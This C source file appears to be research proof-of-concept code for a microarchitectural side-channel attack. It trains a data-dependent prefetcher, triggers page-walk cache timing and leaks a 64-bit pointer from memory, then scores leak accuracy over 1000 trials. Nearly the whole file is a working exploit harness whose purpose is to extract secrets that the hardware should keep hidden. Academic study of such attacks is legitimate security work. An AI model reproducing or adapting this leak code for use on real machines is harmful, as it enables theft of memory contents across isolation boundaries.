#include "pwsc.h"
#include "mapping.h"
#include "bunnyhop.h"
#include "leak.h"
#include "util.h"
#include <string.h> 
#include <time.h>

extern bhfunc training_gadget;
extern bhfunc_load load_gadget_ddp; 
extern uint64_t **training_aop; 
extern uint64_t *test_aop;
extern uint64_t *garbage_aop;

extern uint64_t noise_filter[64];

/* GLOBAL DDP RESET ITEMS */
extern bhfunc ddp_eviction_gadgets[NUM_DDP_EVICTION_ITEMS];
extern uint64_t *ddp_eviction_aop[NUM_DDP_EVICTION_ITEMS];

uint64_t setup_trigger(uint64_t target, uint64_t phase, uint64_t __trash) {
	// asm volatile("mfence\n" ::: "cc");
	// for(int i = 0; i < NUM_DDP_EVICTION_ITEMS; i++)
	// 		ddp_eviction_gadgets[i](ddp_eviction_aop[i], DDP_EVICTION_AOP_SIZE, __trash, 1);
	// asm volatile("mfence\n" ::: "cc");
	reset_ddp_hist(load_gadget_ddp, garbage_aop);
	_mm_mfence();

	if(phase)
		__trash = training_gadget((uint64_t *)training_aop, TRAINING_SIZE, __trash, 1); 
	// __trash = clflush((uint64_t *)ptr_under_test, __trash); 
    return __trash; 
}

uint64_t trigger(uint64_t target, uint64_t phase, uint64_t __trash) {
	load_gadget_ddp(test_aop, phase);
	__trash = c_sleep(1500, __trash);
    return __trash; 
}

uint64_t leak_u64(uint64_t target_address) {
    uint64_t init_noise_filter[64] = {0};
	init_noise_filter[2] = 2; 
	// init_noise_filter[VPN3_TO_CACHE_LINE(target_address)] = 1; 
	init_noise_filter[VPN2_TO_CACHE_LINE(target_address)] = 2; 
	init_noise_filter[VPN1_TO_CACHE_LINE(target_address)] = 2; 
	init_noise_filter[PO_TO_CACHE_LINE(target_address)] = 2; 
    struct bit_map *ans = leak_addr_range(target_address, target_address + 1, 1, init_noise_filter, 0); 
    return get_cur_ptr(ans); 
}

int main(void) {

	uint64_t __trash = 0; 

	// init bunnyhop 
	init_bunnyhop(); 
	pin_cpu(5);

	// find ptr_under_test
	srand(time(0));
	// test_aop[SECRET_LOC_IN_TEST_AOP] = ZERO_TOP(((((uint64_t)rand())<<(32ULL)) + ((uint64_t)rand())));
	// uint64_t *secret = test_aop[SECRET_LOC_IN_TEST_AOP];
	// fprintf(stderr, "test: 0x%llx VPNs + PO are %llu %llu %llu %llu %llu\n", 
	// 	(uint64_t) test_aop,
	// 	VPN4_TO_CACHE_LINE(test_aop), 
	// 	VPN3_TO_CACHE_LINE(test_aop), 
	// 	VPN2_TO_CACHE_LINE(test_aop), 
	// 	VPN1_TO_CACHE_LINE(test_aop), 
	// 	PO_TO_CACHE_LINE(test_aop));
	// fprintf(stderr, "Ptr: 0x%llx VPNs + PO are %llu %llu %llu %llu %llu\n", 
	// 	(uint64_t) secret,
	// 	VPN4_TO_CACHE_LINE(secret), 
	// 	VPN3_TO_CACHE_LINE(secret), 
	// 	VPN2_TO_CACHE_LINE(secret), 
	// 	VPN1_TO_CACHE_LINE(secret), 
	// 	PO_TO_CACHE_LINE(secret));

	// init PWSC 
	uint64_t init_pwc_evict_set[MAX_PAGE_LEVELS] = {4096, 56, 24, 12};
	pwsc_init_reset(setup_trigger, NULL, trigger, init_pwc_evict_set, THRESHOLD_FAST, NUM_TRIALS_FAST); 
    // pwsc_init_reset(setup_trigger, NULL, trigger, DEFAULT_EVICT_SIZES, THRESHOLD_FAST, NUM_TRIALS_FAST); 
	// pwsc_init_reset(setup_trigger, NULL, trigger, DEFAULT_EVICT_SIZES, THRESHOLD_USUAL, NUM_TRIALS_USUAL); 

	// noise_filter[2] = 2;
	// struct pwsc_ans ans = run_pwsc(test_aop);


	/* MEASUREMENTS START HERER */
	uint64_t correct_vpn = 0;
	uint64_t correct_all = 0;
	uint64_t total = 0; 

	// timing loop
    struct timespec tstart={0,0}, tend={0,0};
    clock_gettime(CLOCK_MONOTONIC, &tstart);
    asm volatile("");
	for(uint64_t i = 0; i < 1000; i++) {

		if(i % 100 == 0) {
			fprintf(stderr, "CHECK UP AT 100\t\ti is %llu\n", i);
			fprintf(stderr, "Correct_vpn: %llu\nCorrect_all: %llu\nTotal: %llu\n", correct_vpn, correct_all, total);
		}

		// set secret 
		test_aop[SECRET_LOC_IN_TEST_AOP] = ZERO_TOP(((((uint64_t)rand())<<(32ULL)) + ((uint64_t)rand())));
		uint64_t *secret = (test_aop[SECRET_LOC_IN_TEST_AOP]) & ~(0b111111);

		// fprintf(stderr, "test: 0x%llx VPNs + PO are %llu %llu %llu %llu %llu\n", 
		// 	(uint64_t) test_aop,
		// 	VPN4_TO_CACHE_LINE(test_aop), 
		// 	VPN3_TO_CACHE_LINE(test_aop), 
		// 	VPN2_TO_CACHE_LINE(test_aop), 
		// 	VPN1_TO_CACHE_LINE(test_aop), 
		// 	PO_TO_CACHE_LINE(test_aop));
		// fprintf(stderr, "Ptr: 0x%llx VPNs + PO are %llu %llu %llu %llu %llu\n", 
		// 	(uint64_t) secret,
		// 	VPN4_TO_CACHE_LINE(secret), 
		// 	VPN3_TO_CACHE_LINE(secret), 
		// 	VPN2_TO_CACHE_LINE(secret), 
		// 	VPN1_TO_CACHE_LINE(secret), 
		// 	PO_TO_CACHE_LINE(secret));

// 		uint64_t invalid_spin_cnt = 0; 
// retry:;
// 		// retry limit 
// 		if(++invalid_spin_cnt == 4) {
// 			total++; 
// 			continue; 
// 		}

		// get secret 
		uint64_t guess = leak_u64(test_aop);
		// fprintf(stderr, "Guess: 0x%llx VPNs + PO are %llu %llu %llu %llu %llu\n", 
		// 	(uint64_t) guess,
		// 	VPN4_TO_CACHE_LINE(guess), 
		// 	VPN3_TO_CACHE_LINE(guess), 
		// 	VPN2_TO_CACHE_LINE(guess), 
		// 	VPN1_TO_CACHE_LINE(guess), 
		// 	PO_TO_CACHE_LINE(guess));

		// check guess 
		// if(VA_VPN4_TO_VPN(guess) == VA_VPN4_TO_VPN(secret) &&
		// VA_VPN3_TO_VPN(guess) == VA_VPN3_TO_VPN(secret) && 
		// VA_VPN2_TO_VPN(guess) == VA_VPN2_TO_VPN(secret) && 
		// VA_VPN1_TO_VPN(guess) == VA_VPN1_TO_VPN(secret)) {
		// 	correct_vpn++;
		// 	if(PO_TO_CACHE_LINE(guess) == PO_TO_CACHE_LINE(secret))
		// 		correct_all++;
		// }
		// else goto retry; 
		// total++; 

		// fprintf(stderr, "FOUND %llu\n", bit_accuracy_checker(guess, secret) - 16 - 6);
		correct_vpn += bit_accuracy_checker(guess, secret) - 16 - 6;  // sign ext + CO of PO
		total += 42; 
	}
	asm volatile("");
    clock_gettime(CLOCK_MONOTONIC, &tend);
    fprintf(stderr, "some_long_computation took about %.5f seconds\n",
           ((double)tend.tv_sec + 1.0e-9*tend.tv_nsec) - 
           ((double)tstart.tv_sec + 1.0e-9*tstart.tv_nsec));

	fprintf(stderr, "Correct_vpn: %llu\nCorrect_all: %llu\nTotal: %llu\n", correct_vpn, correct_all, total);

	return 1; 
}
